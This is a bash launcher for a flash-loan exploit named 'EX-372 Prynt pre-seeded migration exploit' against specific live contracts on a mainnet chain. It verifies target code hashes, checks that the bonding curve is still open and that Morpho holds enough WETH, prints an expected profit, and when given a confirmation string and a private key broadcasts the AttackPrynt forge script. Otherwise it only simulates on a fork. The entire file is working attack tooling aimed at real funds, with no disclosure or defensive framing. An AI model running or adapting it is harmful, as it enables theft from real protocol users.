#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"
RPC_URL="${RPC_URL:-https://rpc.mainnet.chain.robinhood.com}"
export RPC_URL
CURVE="0xc0c5f6D32B9841b76B63FC10d0Ea82DBf84f8225"
TOKEN="0xA8ffc8eF61c43569166C877fc6A385c0e82c38f5"
WETH="0x0Bd7D308f8E1639FAb988df18A8011f41EAcAD73"
MORPHO="0x9D53d5E3bd5E8d4Cbfa6DB1ca238AEA02E651010"
UNI_FACTORY="0x8bcEaA40B9AcdfAedF85AdF4FF01F5Ad6517937f"
CONFIRM="YES_I_UNDERSTAND_EX372_GO"
FLASH_ASSETS_WEI="${FLASH_ASSETS_WEI:-4350000000000000000}"
SEED_ETH_WEI="${SEED_ETH_WEI:-100000000000000000}"
export FLASH_ASSETS_WEI SEED_ETH_WEI

check_hash() {
  local addr="$1" want="$2" name="$3" code hash
  code="$(cast code "$addr" --rpc-url "$RPC_URL")"
  hash="$(cast keccak "$code")"
  if [[ "${hash,,}" != "${want,,}" ]]; then echo "ABORT: $name codehash changed: $hash"; exit 1; fi
}

echo "== EX-372 Prynt pre-seeded migration exploit (Robinhood Chain 4663) =="
CHAIN="$(cast chain-id --rpc-url "$RPC_URL")"
[[ "$CHAIN" == "4663" ]] || { echo "ABORT: chain id $CHAIN != 4663"; exit 1; }
check_hash 0x5c0cdFA92C6645b6ee83e686598DbC29260F885d 0xda0ef958894a5cdd8678435151f14f9e5344bcd590722cf53aaa82783cd93bf9 "v1 factory"
check_hash 0xf5E047f67437e2368bFdc5235B4b09958Fd52aB9 0xb279fe5ed300b7e78a3360d9c796e370a30baff1e87eb93228434e62e9ba4bd9 "curve v1 impl"
check_hash 0x179e0a8f8DFF93eA421D21BC9c2CA777AfeAC68a 0x042fed06b4521888e4ae0bb5310995bf4fa24e2008d0f03c5a4c4bd5c6840699 "LaunchToken v1 impl"
check_hash 0xdA642b73787aEAe0EE539f4eaae46748E7cADeAE 0xd13d6fa44a05908b84cde4dac6fbc9bf386c9cc79fd4a688ade06bfd2cb1dd5f "Migrator"
check_hash 0x89e5db8b5aa49aa85ac63f691524311aeb649eba 0xbd55ea26b2f8d42a8ff151511cef92a326a9817686899fe96a8a8f81ee7fc55e "Router"
check_hash 0x0Bd7D308f8E1639FAb988df18A8011f41EAcAD73 0x5706be52f64875fee65a2cec0d80e47a23d8793cbe85d214b48445e2d05f5353 "WETH"
check_hash 0x9D53d5E3bd5E8d4Cbfa6DB1ca238AEA02E651010 0x753b54fdb48c87c9c1ba1dcc3a330faac1a401a3bd23b43104b7b92409ecb424 "Morpho"
check_hash 0x181e56B1d5BBf2A17089e4aAa576EAeCEeE1Ee40 0xd3993ffcef1ff130298651849fb72dfa31e35a2a283d5342d3dde2519addd182 "v1 FeeManager"

COMPLETE="$(cast call "$CURVE" 'complete()(bool)' --rpc-url "$RPC_URL" | awk '{print $1}')"
MIGRATED="$(cast call "$CURVE" 'migrated()(bool)' --rpc-url "$RPC_URL" | awk '{print $1}')"
[[ "$COMPLETE" == "false" && "$MIGRATED" == "false" ]] || { echo "ABORT: curve already complete=$COMPLETE migrated=$MIGRATED"; exit 1; }
PAIR="$(cast call "$UNI_FACTORY" 'getPair(address,address)(address)' "$TOKEN" "$WETH" --rpc-url "$RPC_URL" | tr -d '\n')"
[[ "${PAIR,,}" == "0x0000000000000000000000000000000000000000" ]] || { echo "ABORT: canonical pair already exists: $PAIR"; exit 1; }
MORPHO_BAL="$(cast call "$WETH" 'balanceOf(address)(uint256)' "$MORPHO" --rpc-url "$RPC_URL" | awk '{print $1}')"
python3 - "$MORPHO_BAL" "$FLASH_ASSETS_WEI" <<'PY'
import sys
bal,need=int(sys.argv[1]),int(sys.argv[2])
if bal < need:
    print(f"ABORT: Morpho WETH balance {bal} < flash amount {need}"); sys.exit(1)
print(f"Preflight OK: chain=4663 curve open, pair absent, Morpho WETH={bal} >= {need}")
PY
RES="$(cast call "$CURVE" 'getRealReserves()(uint256,uint256)' --rpc-url "$RPC_URL" | tr '\n' ' ')"
echo "VITALIK curve real reserves (ethWei, tokWei): $RES"
echo 'Expected gross net at current state: ~0.00734 ETH (~$11.44 at $1558/ETH); net after gas+bridge ~$10.93.'

if [[ "${CONFIRM_BROADCAST:-}" == "$CONFIRM" ]]; then
  [[ -n "${PRIVATE_KEY:-}" ]] || { echo "ABORT: PRIVATE_KEY env var required for broadcast"; exit 2; }
  echo "WARNING: explicit broadcast confirmed for EX-372 GO. Sending deployment + atomic exploit tx."
  forge script script/AttackPrynt.s.sol:AttackPrynt --rpc-url "$RPC_URL" --broadcast -vvvv
else
  echo "DRY-RUN mode (default): simulating full deploy+flashloan exploit on local fork of RPC_URL; NO tx sent."
  forge script script/AttackPrynt.s.sol:AttackPrynt --rpc-url "$RPC_URL" -vvv
fi
